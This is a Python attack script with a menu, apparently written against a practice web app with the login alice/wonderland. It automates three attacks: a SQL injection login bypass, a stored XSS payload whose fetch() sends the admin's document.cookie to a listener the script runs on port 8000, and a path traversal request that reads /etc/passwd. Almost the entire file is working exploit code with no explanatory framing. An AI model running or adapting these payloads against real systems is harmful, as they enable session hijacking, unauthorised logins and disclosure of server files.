import requests
import urllib.parse
import re
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer
import sys
import time
import socket

target = "http://proxy"
cookie_received = None

# === Stealing cookies via XSS listener ===
class StealHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        global cookie_received
        parsed = urllib.parse.urlparse(self.path)
        query = urllib.parse.parse_qs(parsed.query)
        cookie = query.get('cookie', [''])[0]
        cookie_received = cookie
        print(f"\n[*] Stolen cookie: {cookie}")
        self.send_response(200)
        self.end_headers()
        self.wfile.write(b"OK")

def run_listener():
    print("[*] Listening for stolen cookies on http://0.0.0.0:8000/log?cookie=...")
    server = HTTPServer(("0.0.0.0", 8000), StealHandler)
    server.socket.settimeout(1)  # 1-second timeout per request

    timeout = 60
    start_time = time.time()

    while cookie_received is None:
        if time.time() - start_time > timeout:
            return
        try:
            server.handle_request()
        except socket.timeout:
            pass  # No request this second, loop again

# === SQL injection attack ===
def sqli_attack(auto=False):
    print("\n[*] SQL Injection Mode")
    if auto:
        username = "1' OR '1'='1"
        password = "1' OR '1'='1"
    else:
        username = input("Enter SQLi payload for username: ")
        password = input("Enter SQLi payload for password: ")

    print("[*] Sending login request...")
    r = requests.post(f"{target}/index.php", data={
        "username": username,
        "password": password
    })

    if "Welcome" in r.text:
        match = re.search(r"Welcome, ([a-zA-Z0-9_]+)", r.text)
        user = match.group(1) if match else "unknown"
        print(f"[✅] SQL Injection SUCCESS! Logged in as: {user}")
    else:
        print("[❌] SQL Injection failed.")

# === XSS attack ===
def xss_attack(auto=False):
    global cookie_received
    cookie_received = None

    print("\n[*] XSS Attack Mode")
    payload = (
        "<script>fetch('http://localhost:8000/log?cookie='+document.cookie)</script>"
        if auto else input("Enter XSS payload: ")
    )

    print("[*] Logging in as alice...")
    session = requests.Session()
    session.post(f"{target}/index.php", data={"username": "alice", "password": "wonderland"})

    print("[*] Submitting XSS payload...")
    session.post(f"{target}/report.php", data={"report": payload})

    listener_thread = threading.Thread(target=run_listener)
    listener_thread.start()

    print("[~] Waiting for admin to visit and trigger XSS...")
    listener_thread.join()

    if cookie_received:
        print(f"[✅] Admin cookie stolen: {cookie_received}")
    else:
        print("[❌] Timeout — no cookie received.")

# === Path Traversal Attack ===
def path_traversal_attack(auto=False):
    print("\n[*] Path Traversal Mode")

    session = requests.Session()
    login_response = session.post(f"{target}/index.php", data={"username": "alice", "password": "wonderland"})

    if "Welcome" not in login_response.text:
        print("[❌] Login failed. Cannot proceed with path traversal.")
        return

    payload = "../../../../etc/passwd" if auto else input("Enter file path to attempt traversal: ")
    encoded_payload = urllib.parse.quote(payload)
    url = f"{target}/note.php?note={encoded_payload}"

    print(f"[*] Sending authenticated request to: {url}")
    r = session.get(url)

    if r.status_code == 200 and "Note not found" not in r.text:
        print("[✅] Possible Path Traversal Success:")
        print(r.text)
    else:
        print("[❌] Path traversal failed or blocked.")

# === Interactive Menu ===
def menu():
    while True:
        print("\nWhat attack do you want to perform?")
        print("1. SQL Injection (bypass login)")
        print("2. XSS (steal admin cookie)")
        print("3. Path Traversal")
        print("4. Quit")
        choice = input("Enter 1, 2, 3 or 4: ").strip()

        if choice == "1":
            sqli_attack()
        elif choice == "2":
            xss_attack()
        elif choice == "3":
            path_traversal_attack()
        elif choice == "4":
            print("Exiting.")
            break
        else:
            print("Invalid choice.")

# === Entry Point ===
if __name__ == "__main__":
    if len(sys.argv) > 1 and sys.argv[1] == "--auto":
        print("[*] Running in automatic mode...")
        sqli_attack(auto=True)
        xss_attack(auto=True)
        path_traversal_attack(auto=True)
    else:
        menu()
